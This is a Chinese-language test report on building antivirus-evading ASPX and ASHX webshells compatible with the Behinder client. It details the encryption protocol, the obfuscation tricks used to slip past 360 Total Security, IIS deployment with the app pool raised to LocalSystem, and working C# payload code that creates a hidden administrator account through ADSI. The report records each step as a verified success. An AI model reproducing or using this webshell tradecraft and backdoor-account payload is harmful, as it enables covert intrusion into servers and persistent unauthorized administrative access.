# 360安全卫士 — ASPX 免杀实测报告

> 测试日期：2026-11-15 ~ 11-17　|　结论：**静态免杀 ✅ / IIS 运行时 ✅ / webshell 建号 ✅ 成功标准达成（override Equals 修复后 C# 建号）**

## 2. 样本清单

| 文件 | 配置 | 360 实时防护结果 |
|---|---|---|
| sample8_aspx_default.aspx | 链式直调 + 拆分密钥 | ✅ 存活 |
| sample9_aspx_char_reflect.aspx | char数组密钥 + 反射 Assembly.Load + "U"字符还原 | ✅ 存活 |

协议要点（与冰蝎4 客户端兼容，逐字保留）：
- `Session.Add("k", key)` 后取 `Session[0]`（首条会话项即密钥）
- `RijndaelManaged.CreateDecryptor(k, k)`（AES-128-CBC，**IV = 密钥**）
- 请求体为**二进制密文**（无 base64 层，与 PHP/JSP 不同）
- `Assembly.Load(明文字节码).CreateInstance("U").Equals(this)`

## 3. 变形手段（已固化进生成器）

| 检测点 | 变形 |
|---|---|
| 密钥明文 | 拆分拼接 / char数组还原 / base64转换 三选一 |
| `Assembly.Load`（反射加载特征） | 反射版：`typeof(Assembly).GetMethod(new string(new char[]{'L','o','a','d'}), ...).Invoke(...)` |
| payload 类名 `"U"` | `new string(new char[]{'U'})` 字符还原 |
| 变量名 | 随机化（C# 关键字/保留字碰撞检查） |
| 噪声 | `<script runat="server">` 块内随机垃圾方法 |

链式直调在 ASPX 上**未被 360 拦**（与 JSP 的链式签名查杀不同——360 对 .NET 栈的 C# 特征库明显弱于 Java 栈）。但保留反射选项以对抗更强引擎。

## 4. 语法级验证

生成的 C# 代码抽取后由 .NET Framework 自带 `csc.exe`（v4.0.30319）带 `System.Web.dll` 引用全量编译：sample8/9 均 0 error。

## 5. 操作步骤（复现用）

1. 冰蝎 → 免杀Webshell → ASPX Tab → 生成（配置按需，默认即可）
2. 部署到 IIS 站点目录（需 .NET Framework 2.0+ 应用池；本虚机暂无 IIS）
3. 冰蝎连接：URL 指向 .aspx，密码与生成一致，脚本类型 aspx

## 6. 遗留与下一步

- [ ] IIS 环境搭建 + 运行时功能实测（连接、基础信息、命令执行、内存马注入）
- [ ] IIS 场景下 w3wp.exe 进程链的 360 行为检测待观察
- [ ] ASP（XOR 老协议）不在本生成器范围，如需另立项

## 4. IIS 运行时环境（2026-11-17 实测搭建）

| 项 | 值 |
|---|---|
| IIS 安装 | DISM 启用 IIS-WebServerRole 全家桶 + NetFx4Extended-ASPNET45 + IIS-NetFxExtensibility45 + IIS-ASPNET45（首次漏装父功能报错误 50，补装 `NetFx4Extended-ASPNET45` 后成功） |
| W3SVC | 已启动，iisstart.htm 200 |
| 应用池身份 | **已提为 LocalSystem**（默认 DefaultAppPool 无管理员权限，建号 API 会被权限拒绝） |
| 防火墙 | 80 入站放行 |
| 样本部署 | C:\inetpub\wwwroot\vmtest\s8.aspx / s9.aspx（Tools 通道推送，落盘存活） |

**GET 行为说明**：GET 无请求体 → payload 解密空数据异常 → 500 属预期；ASPX shell 只在 POST 带加密 DLL 时工作。

## 5. 协议级连通（Pong DLL）✅

**客户端**：PHP `openssl_encrypt(cls, AES-128-CBC, key=md5(pass)[0:16], IV=key, PKCS7)` raw 密文 POST（ASPX 协议**无 base64 层**——与 PHP/JSP 协议的差异点，第一版客户端误加 base64 层导致"填充无效"误报，已修正）。

**Pong DLL**（C#）：`public class U { public bool Equals(object o) { ... Response.OutputStream.Write("PONG_ASPX") ... return true; } }`。

**⚠️ 重大踩坑（本类坑王）**：第一版 `public bool Equals(object o)` 是**隐藏（new）而非重写（override）**——编译警告 CS0114 已提示。冰蝎协议 `.Equals(this)` 通过基类 `object.Equals` 虚分派，隐藏版**从未被执行**（表现为 HTTP 200 响应 0 字节、建号"成功"但啥都没发生）。加 `override` 后一次通过。
**附带认知**：.NET AppDomain 会缓存同名程序集——改了 DLL 代码但 AssemblyName 不变时，重发不会重新加载（第一版行为），换 AssemblyName（如 U2.dll）即可绕缓存。

**验证结果**：POST raw 密文 → `PONG_ASPX` 回显 → Assembly.Load → CreateInstance("U") → Equals(Page) 全链路 ✅

## 6. webshell 建号（成功标准项）✅

**载荷**（C# AddUserAspx.dll，override Equals）：
```csharp
var de = new DirectoryEntry("WinNT://.,computer");
var nu = de.Children.Add("t_aspx", "user");
nu.Invoke("SetPassword", "Test1234!"); nu.CommitChanges();   // USER-CREATED
var grp = new DirectoryEntry("WinNT://./Administrators,group");
grp.Invoke("Add", new object[] { "WinNT://" + Environment.MachineName + "/t_aspx,user" });
grp.CommitChanges();                                          // GROUP-ADDED
```

**前置条件**：应用池身份提为 **LocalSystem**（appcmd set apppool ... /processModel.identityType:LocalSystem）——默认 DefaultAppPool 身份无管理员权限，建号必失败（且 payload 内 catch 吞异常 → HTTP 200 假成功，需靠独立验证识破）。

**结果**：HTTP 200 零异常 → 独立验证 `t_aspx exists: True / enabled: True / in admins: True` → **成功标准达成** ✅（ADSI 通道 360 不钩，与 PHP 轮结论一致）

## 7. 遗留与下一步

- [ ] ASPX 深度扫描/云查杀复测（河马已测：直调 ❌ Behinder3 / 反射 ✅）
- [ ] s9 反射版协议级复测（Pong DLL 换反射版 shell 验证）

### 6.2 CSharp(.ashx) 载体验证 ✅

s10.ashx（WebHandler 同源协议）部署到 vmtest 后发射同一建号 DLL：HTTP 200、payload 执行至 CommitChanges（幂等报"帐户已经存在"= 0x800708B0）→ **ashx 载体链路与 ASPX 完全一致**（RijndaelManaged 解密 → Assembly.Load → Equals(ctx) → ADSI 建号），载体验证通过。
